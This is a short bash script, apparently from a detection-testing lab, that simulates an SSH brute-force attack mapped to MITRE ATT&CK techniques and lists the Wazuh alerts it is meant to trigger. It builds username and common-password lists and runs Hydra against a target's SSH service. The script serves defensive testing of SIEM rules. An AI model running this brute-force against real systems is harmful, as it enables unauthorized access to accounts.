#!/usr/bin/env bash
# Scenario 2 - SSH brute force, then success. ATT&CK T1110.001 -> T1078
# Expected: Wazuh 5760 x N -> 100100 (brute force) -> 100101 (login after brute force, level 14)
. /attacks/lib.sh
printf '%s\n' admin root deploy test > /tmp/users.txt
printf '%s\n' 123456 password qwerty letmein admin123 welcome1 summer2024 > /tmp/pass.txt
banner "Hydra against ssh://$TARGET"
hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 -f "ssh://$TARGET" || true
